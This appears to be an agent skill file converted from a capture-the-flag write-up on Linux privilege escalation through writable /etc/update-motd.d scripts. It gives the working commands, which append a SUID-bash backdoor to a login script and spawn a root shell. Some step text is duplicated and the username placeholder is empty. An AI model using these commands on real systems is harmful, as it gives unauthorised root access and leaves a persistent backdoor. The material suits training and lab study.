---
id: challenge-update-motd-privilege-escalation-70e95d
name: update motd privilege escalation
description: If we have permission to modify files in this directory, we can inject arbitrary code and execute when logging in.
category: pwn
triggers: [update motd privilege escalation, general, unknown, update, motd, privilege, escalation]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-96810cbd8987
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# update motd privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-96810cbd8987.json` (`TECH-228641C216EC99DB`)
**Source validation:** `imported`

## When to use

- update motd privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we have permission to modify files in this directory, we can inject arbitrary code and execute when logging in.

```bash
ls -al /etc/update-motd.d/
```

### 2. Exploitation

Run the following code to copy bash binary and give suid to this file. Replace with your current user name. After that, log out and log in again with SSH. The above script should be executed. Now execute the following command under /home/. We should get a root shell.

```bash
echo "cp /bin/bash /home//bash && chmod u+s /home//bash" >> /etc/update-motd.d/00-header
```

### 3. Exploitation (command 2)

Run the following code to copy bash binary and give suid to this file. Replace with your current user name. After that, log out and log in again with SSH. The above script should be executed. Now execute the following command under /home/. We should get a root shell.

```bash
./bash -p
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
